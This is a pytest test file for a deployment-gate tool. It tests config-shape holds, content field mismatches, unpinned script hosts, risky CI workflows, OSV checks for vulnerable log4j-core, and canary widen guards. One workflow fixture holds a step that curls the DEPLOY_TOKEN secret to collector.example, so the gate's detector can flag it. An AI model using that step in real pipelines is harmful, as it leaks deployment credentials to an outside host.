"""Change types beyond one npm install: config, content, web script, workflow, known vulns, fleet widen.

All fixtures are fictional. tests/data/osv_maven_log4j-core_2.14.1.json is one real OSV.dev reply
(POST https://api.osv.dev/v1/query for Maven org.apache.logging.log4j:log4j-core 2.14.1), read once on 2026-12-02.
"""

from __future__ import annotations

import json
from datetime import datetime, timezone
from pathlib import Path

import pytest

from shipgate import advisories, change_checks, change_kinds, fleet
from shipgate.preinstall import check_known_vulns, check_workflows, evaluate

DATA = Path(__file__).parent / "data"
FIXTURES = Path(__file__).resolve().parents[2] / "fixtures"
PIN = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262"
GOOD = "I need tzdata-lite for the timezone fix, it is a new package and the install script fetches timezone data, I accept the risk"


def _open(client, text: str) -> dict:
    opened = client.post("/api/v1/talk", json={"text": text}).json()
    assert opened["accepted"] is True, opened
    return opened


def _check(gate: dict, check_id: str) -> dict:
    return next(item for item in gate["checks"] if item["id"] == check_id)


def _prompt(client, opened: dict) -> str:
    return client.get(f"/api/v1/voice/{opened['session_id']}").json()["session"]["prompt"]


# 1. Change kinds


@pytest.mark.parametrize(
    "line,kind",
    [
        ("push config bot-features", "config"),
        ("ship push content sensor-rules", "content"),
        ("ship demo-payments", "release"),
        ("install lodahs", "dependency"),
        ("install esbuild@0.28.2", "dependency"),
    ],
)
def test_release_line_gives_a_change_kind(line, kind):
    assert change_kinds.parse_line(line)[0] == kind
    assert change_kinds.incident_class(kind)


def test_ci_payload_gives_a_change_kind():
    assert change_kinds.kind_for_ci({".github/workflows/ci.yml": "on: push"}) == "workflow"
    assert change_kinds.kind_for_ci({"rules/x.json": '{"kind": "content_update"}'}) == "content"
    assert change_kinds.kind_for_ci({"page.html": '<script src="https://a.example/x.js"></script>'}) == "web-script"
    assert change_kinds.kind_for_ci({"src/app.py": "print(1)"}) == "release"


def test_incident_class_is_short_and_never_claims_a_stop():
    for text in change_kinds.INCIDENT_CLASS.values():
        assert len(text) <= 110
        assert "would have" not in text.lower() and "prevent" not in text.lower()


@pytest.mark.parametrize(
    "line,kind",
    [
        ("ship demo-payments", "release"),
        ("install lodahs", "dependency"),
        ("push config bot-features", "config"),
        ("push content sensor-rules", "content"),
        ("ship web-checkout", "web-script"),
    ],
)
def test_snapshot_exposes_change_kind_and_incident_class(client, line, kind):
    opened = _open(client, line)
    assert opened["gate"]["change_kind"] == kind
    assert opened["gate"]["incident_class"] == change_kinds.INCIDENT_CLASS[kind]
    viewed = client.get(f"/api/v1/gates/{opened['gate_id']}").json()
    assert viewed["change_kind"] == kind


def test_config_incident_class_text():
    assert change_kinds.incident_class("config") == "Config file grew past its limit (the class behind the Nov 2025 CDN outage)"


# 2. Config shape check


def _bot(name: str) -> str:
    return (FIXTURES / "config-bot-features" / name).read_text(encoding="utf-8")


def test_doubled_feature_file_holds_with_plain_words():
    policy = change_checks.load_policy()
    found = change_checks.check_config_shape(_bot("new.json"), _bot("last-good.json"), "bot-features", 200, policy)
    assert found["decision"] == "hold"
    assert found["headline"] == "Feature file doubled: 260 entries, limit 200. Last good had 130."
    assert "130 entry names appear more than once." in found["reason"]
    assert found["shape"]["entries"] == 260 and found["shape"]["last_good_entries"] == 130


def test_steady_feature_file_is_within_limits():
    found = change_checks.check_config_shape(_bot("steady.json"), _bot("last-good.json"), "bot-features", 200, change_checks.load_policy())
    assert found["decision"] == "allow"
    assert found["reason"] == "Feature file shape is within limits: 132 entries, limit 200. Last good had 130."


def test_config_shape_type_change_removal_and_missing_limit_hold():
    last = json.dumps({"kind": "feature_config", "features": [{"name": "a", "weight": 1}, {"name": "b", "weight": 2}]})
    typed = json.dumps({"kind": "feature_config", "features": [{"name": "a", "weight": "1"}, {"name": "b", "weight": 2}]})
    removed = json.dumps({"kind": "feature_config", "features": [{"name": "a", "weight": 1}]})
    policy = change_checks.load_policy()
    typed_check = change_checks.check_config_shape(typed, last, "x", 10, policy)
    assert typed_check["decision"] == "hold" and "a.weight from number to string" in typed_check["reason"]
    removed_check = change_checks.check_config_shape(removed, last, "x", 10, policy)
    assert removed_check["decision"] == "hold" and "It removes 1 entries: b." in removed_check["reason"]
    unlimited = change_checks.check_config_shape(last, last, "x", None, policy)
    assert unlimited["decision"] == "hold" and "No entry limit is declared" in unlimited["reason"]


def test_config_shape_fails_closed():
    assert change_checks.check_config_shape("{}", "{}", "x", 10, None)["decision"] == "block"
    assert change_checks.check_config_shape("not json", "{}", "x", 10, {})["decision"] == "block"
    assert change_checks.check_config_shape("{}", None, "x", 10, {})["decision"] == "hold"


def test_push_config_trip_holds_and_pages_one_plain_sentence(client):
    opened = _open(client, "push config bot-features")
    gate = opened["gate"]
    assert gate["status"] == "awaiting" and opened["decision"] == "hold"
    assert _check(gate, "e12")["decision"] == "hold"
    assert gate["headline"] == "Feature file doubled: 260 entries, limit 200. Last good had 130."
    assert "Here is why this is held. Feature file doubled: 260 entries, limit 200. Last good had 130." in _prompt(client, opened)
    assert opened["session_id"]


def test_push_config_under_thresholds_is_allowed_automatically_and_audited(client):
    opened = _open(client, "push config bot-features-steady")
    assert opened["automatic"] is True
    assert opened["session_id"] is None
    gate = opened["gate"]
    assert gate["status"] == "rolling_out" and gate["rollout"]["percent"] == 10
    assert gate["provider_label"] == "automatic" and gate["live_gemini"] is False
    kinds = [item["kind"] for item in gate["audit_events"]]
    assert "change.auto_allowed" in kinds
    # A health spike on the canary still pages a person.
    spike = client.post(f"/api/v1/gates/{opened['gate_id']}/rollout/health", json={"error_rate": 0.2}).json()
    assert spike["spike"] is True
    assert client.get(f"/api/v1/gates/{opened['gate_id']}").json()["session_id"]


def test_automatic_config_path_can_be_turned_off(client, monkeypatch):
    monkeypatch.setenv("SHIPGATE_AUTO_ALLOW_CONFIG", "0")
    opened = _open(client, "push config bot-features-steady")
    assert opened.get("automatic") is not True
    assert opened["gate"]["status"] == "awaiting" and opened["session_id"]


def test_automatic_config_path_fails_closed_without_the_policy_file(client, monkeypatch, tmp_path):
    monkeypatch.setenv("SHIPGATE_CHANGE_POLICY", str(tmp_path / "missing.json"))
    opened = _open(client, "push config bot-features-steady")
    assert opened.get("automatic") is not True
    assert _check(opened["gate"], "e12")["decision"] == "block"


# 3. Content field count and canary ring


def _rules(name: str) -> str:
    return (FIXTURES / "content-sensor-rules" / name).read_text(encoding="utf-8")


def test_content_field_mismatch_blocks():
    found = change_checks.check_content_fields(_rules("sensor-rules.json"), _rules("reader.json"))
    assert found["decision"] == "block"
    assert found["reason"] == "Template defines 21 fields; the sensor reads 20."


def test_content_field_match_allows_and_missing_reader_blocks():
    content = json.dumps({"template_type": "t", "fields_per_template": 2, "instances": [{"id": "r1", "fields": ["a", "b"]}]})
    assert change_checks.check_content_fields(content, json.dumps({"reader": "the sensor", "reads": {"t": 2}}))["decision"] == "allow"
    assert change_checks.check_content_fields(content, None)["decision"] == "block"
    assert change_checks.check_content_fields(content, json.dumps({"reads": {}}))["decision"] == "block"
    short = json.dumps({"template_type": "t", "fields_per_template": 2, "instances": [{"id": "r1", "fields": ["a"]}]})
    assert change_checks.check_content_fields(short, json.dumps({"reads": {"t": 2}}))["reason"] == "Instance r1 has 1 fields; the template defines 2."


def test_canary_ring_reuses_fleet_canary():
    everywhere = change_checks.check_canary_ring(_rules("rollout.json"))
    assert everywhere["decision"] == "hold"
    assert everywhere["reason"] == "It goes to every machine in all-hosts at once. There is no canary ring."
    staged = change_checks.check_canary_ring(json.dumps({"kind": "fleet_config", "region": "all", "canary_percent": 5}))
    assert staged["decision"] == "allow"
    assert change_checks.check_canary_ring(None)["decision"] == "hold"


def test_push_content_blocks_and_pages_one_plain_sentence(client):
    opened = _open(client, "push content sensor-rules")
    gate = opened["gate"]
    assert gate["status"] == "blocked" and opened["decision"] == "block"
    assert _check(gate, "e13")["decision"] == "block"
    assert _check(gate, "e14")["decision"] == "hold"
    assert gate["headline"] == "Template defines 21 fields; the sensor reads 20."
    assert "Template defines 21 fields; the sensor reads 20." in _prompt(client, opened)


def test_content_push_never_takes_the_automatic_path():
    from shipgate.services import push_report

    assert push_report("content", "sensor-rules")["auto"] is False


def test_content_widen_waits_for_a_healthy_canary():
    class Stub:
        change_kind = "content"
        rollout = {"percent": 10, "error_rate": None}
        image_digest = "sha256:x"
        announced_sha256 = "x"

    gate = Stub()
    assert fleet.widen_refusal(gate) == "The canary ring has not reported healthy yet."
    gate.rollout = {"percent": 10, "error_rate": 0.2, "baseline_error_rate": 0.01}
    assert fleet.widen_refusal(gate) == "The canary ring is not healthy."
    gate.rollout = {"percent": 10, "error_rate": 0.01, "baseline_error_rate": 0.01}
    assert fleet.widen_refusal(gate) is None


# 4. Web script check


def test_new_script_host_without_integrity_holds_with_the_host_named(client):
    opened = _open(client, "ship web-checkout")
    gate = opened["gate"]
    found = _check(gate, "e15")
    assert found["decision"] == "hold"
    assert found["reason"] == "Page adds a script from cdn.quickshim.example, a host not seen before, with no integrity hash."
    assert opened["decision"] == "hold"
    assert found["reason"] in _prompt(client, opened)


def test_script_rules():
    known = ["static.example"]
    pinned = '+<script src="https://static.example/a.js" integrity="sha384-abc"></script>'
    assert change_checks.check_external_scripts({"diff_text": pinned, "known_script_hosts": known})["decision"] == "allow"
    bare = '+<script src="https://static.example/a.js"></script>'
    assert change_checks.check_external_scripts({"diff_text": "@@\n" + bare, "known_script_hosts": known})["reason"] == (
        "Page adds a script from static.example with no integrity hash."
    )
    new_pinned = '<script src="//new.example/a.js" integrity="sha512-abc"></script>'
    assert change_checks.check_external_scripts({"diff_text": new_pinned, "known_script_hosts": known})["reason"] == (
        "Page adds a script from new.example, a host not seen before."
    )
    removed = '@@\n-<script src="https://gone.example/a.js"></script>'
    assert change_checks.check_external_scripts({"diff_text": removed})["decision"] == "allow"
    assert change_checks.check_external_scripts({"diff_text": '<script src="/static/app.js"></script>'})["decision"] == "allow"


# 5. Workflow check


def _wf(text: str, new: bool = False) -> dict:
    return {"workflow_files": [{"path": ".github/workflows/release.yml", "text": text, "new": new}]}


PINNED_WF = f"on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: {PIN}\n"


def test_workflow_file_rules():
    assert check_workflows(_wf(PINNED_WF))["decision"] == "allow"
    assert check_workflows(_wf(PINNED_WF, new=True))["reason"] == "New workflow file release.yml."
    hosted = PINNED_WF.replace("ubuntu-latest", "[self-hosted, linux]")
    assert check_workflows(_wf(hosted))["reason"] == "Workflow release.yml runs on a self-hosted runner."
    tagged = PINNED_WF.replace(PIN, "some-org/changed-files@v45")
    assert check_workflows(_wf(tagged))["reason"] == "Workflow release.yml uses some-org/changed-files@v45 by a tag, not a commit SHA."
    leaky = PINNED_WF + "      - run: curl -d \"${{ secrets.DEPLOY_TOKEN }}\" https://collector.example/x\n"
    assert check_workflows(_wf(leaky))["reason"] == "Workflow release.yml reads secrets and calls the network."
    assert check_workflows(_wf("on: pull_request_target\n"))["decision"] == "block"


def test_existing_workflow_items_still_work():
    assert check_workflows({"workflows": [{"uses": PIN, "on": ["push"], "permissions": "contents: read"}]})["decision"] == "allow"
    assert check_workflows({})["decision"] == "block"


def test_ci_webhook_holds_a_new_self_hosted_workflow(client):
    hosted = PINNED_WF.replace("ubuntu-latest", "self-hosted")
    body = {
        "repo": "demo-payments",
        "files": {".github/workflows/persist.yml": hosted},
        "added_files": [".github/workflows/persist.yml"],
    }
    gate = client.post("/api/v1/ci/webhook", json=body).json()
    assert gate["change_kind"] == "workflow"
    e3 = [item for item in gate["findings"] if item["rule_id"] == "preinstall-e3"]
    assert e3 and e3[0]["summary"] == "New workflow file persist.yml. Workflow persist.yml runs on a self-hosted runner."
    assert gate["decision"] != "allow"


# 6. Known vulns on OSV.dev


LOG4J = {"ecosystem": "maven", "package_name": "org.apache.logging.log4j:log4j-core", "version": "2.14.1"}


def test_osv_live_lookup_holds_on_a_log4shell_coordinate(monkeypatch):
    recorded = json.loads((DATA / "osv_maven_log4j-core_2.14.1.json").read_text(encoding="utf-8"))
    seen = []

    def fetch(payload):
        seen.append(payload)
        return recorded

    monkeypatch.setenv("SHIPGATE_REGISTRY", "live")
    advisories.set_osv_fetcher(fetch)
    found = check_known_vulns(dict(LOG4J))
    assert seen == [{"package": {"name": "org.apache.logging.log4j:log4j-core", "ecosystem": "Maven"}, "version": "2.14.1"}]
    # Log4Shell is critical (GHSA label and CVSS 10.0), so the live check blocks rather than holds.
    assert found["decision"] == "block" and found["live"] is True
    assert "CVE-2021-44228" in found["reason"]
    assert "critical" in found["reason"]
    assert found["reason"].startswith("OSV lists 8 known vulnerabilities for org.apache.logging.log4j:log4j-core@2.14.1: CVE-2021-44228")


def test_osv_failure_fails_closed(monkeypatch):
    def broken(payload):
        raise TimeoutError("slow")

    monkeypatch.setenv("SHIPGATE_REGISTRY", "live")
    advisories.set_osv_fetcher(broken)
    found = check_known_vulns(dict(LOG4J))
    assert found["decision"] == "hold"
    assert found["reason"] == "advisory lookup failed (TimeoutError); fail closed"
    advisories.set_osv_fetcher(lambda payload: ["not", "an", "object"])
    assert check_known_vulns(dict(LOG4J))["decision"] == "hold"


def test_osv_clean_reply_allows(monkeypatch):
    monkeypatch.setenv("SHIPGATE_REGISTRY", "live")
    advisories.set_osv_fetcher(lambda payload: {})
    assert check_known_vulns(dict(LOG4J))["decision"] == "allow"


def test_fixture_mode_does_not_call_osv(monkeypatch):
    monkeypatch.delenv("SHIPGATE_REGISTRY", raising=False)

    def never(payload):
        raise AssertionError("fixture mode must not call OSV")

    advisories.set_osv_fetcher(never)
    body = json.loads((FIXTURES / "demo-tzdata-lite.json").read_text(encoding="utf-8"))
    report = evaluate(body)
    assert not [item for item in report["checks"] if item["id"] == "11"]
    assert check_known_vulns({"vuln_ids": []})["decision"] == "allow"


# 7. Rollout widen guard


def _rolling(client) -> dict:
    opened = _open(client, "ship demo-payments")
    gid, sid, sha = opened["gate_id"], opened["session_id"], opened["gate"]["artefact_sha256"]
    client.post(f"/api/v1/voice/{sid}/utterance", json={"text": GOOD})
    client.post(f"/api/v1/voice/{sid}/utterance", json={"text": "go", "artefact_sha256": sha})
    shipped = client.post(f"/api/v1/gates/{gid}/tools/ship", headers={"X-Shipgate-Voice-Session": sid})
    assert shipped.status_code == 200
    client.post(f"/api/v1/voice/{sid}/utterance", json={"text": "widen", "artefact_sha256": sha})
    return opened


def test_widen_refused_while_one_target_runs_an_old_build(client):
    from shipgate.store import store

    opened = _rolling(client)
    gid, sid = opened["gate_id"], opened["session_id"]
    gate = store.get_gate(gid)
    fleet.attach(gate, {"targets": [{"name": f"edge-{i:02d}", "ring": 0} for i in range(1, 9)]})
    approved = gate.image_digest
    for i in range(1, 9):
        digest = approved if i != 8 else "sha256:" + "0" * 64
        assert client.post(f"/api/v1/gates/{gid}/fleet/report", json={"target": f"edge-{i:02d}", "digest": digest}).status_code == 200
    refused = client.post(f"/api/v1/gates/{gid}/tools/widen", headers={"X-Shipgate-Voice-Session": sid})
    assert refused.status_code == 409
    assert refused.json()["reason"] == "1 of 8 targets runs an old build."
    assert client.get(f"/api/v1/gates/{gid}").json()["rollout"]["percent"] == 10
    client.post(f"/api/v1/gates/{gid}/fleet/report", json={"target": "edge-08", "digest": approved})
    widened = client.post(f"/api/v1/gates/{gid}/tools/widen", headers={"X-Shipgate-Voice-Session": sid})
    assert widened.status_code == 200 and widened.json()["rollout"]["percent"] == 50


def test_widen_refused_until_every_target_reports(client):
    from shipgate.store import store

    opened = _rolling(client)
    gate = store.get_gate(opened["gate_id"])
    fleet.attach(gate, {"targets": [{"name": "edge-01", "ring": 0}, {"name": "edge-02", "ring": 0}]})
    refused = client.post(f"/api/v1/gates/{gate.id}/tools/widen", headers={"X-Shipgate-Voice-Session": opened["session_id"]})
    assert refused.status_code == 409 and refused.json()["reason"] == "2 of 2 targets have not reported a build."
    assert client.post(f"/api/v1/gates/{gate.id}/fleet/report", json={"target": "edge-99", "digest": "x"}).status_code == 400
    assert client.post("/api/v1/gates/g_missing/fleet/report", json={"target": "edge-01", "digest": "x"}).status_code == 404


def test_widen_without_a_fleet_is_unchanged():
    class Stub:
        change_kind = "release"
        rollout = {"percent": 10}

    assert fleet.widen_refusal(Stub()) is None


# 8. Evidence citations


def test_prenumbered_excerpt_keeps_file_lines_under_its_own_id():
    from shipgate.evidence import build_bundle, validate_citations
    from shipgate.models import Finding

    finding = Finding("preinstall-8", "high", "install code", excerpt_text="[E1:12] fetch(url)\n[E1:40] exec(cmd)")
    text, _nonce, numbered = build_bundle("g", [Finding("preinstall-1", "high", "young"), finding], {})
    assert "[E2:12] fetch(url)" in text and "[E2:40] exec(cmd)" in text
    assert numbered[1].excerpt_id == "E2" and numbered[1].line == 12
    assert validate_citations(text, "Verdict: hold [E1:2] [E2:40]")[0] is True
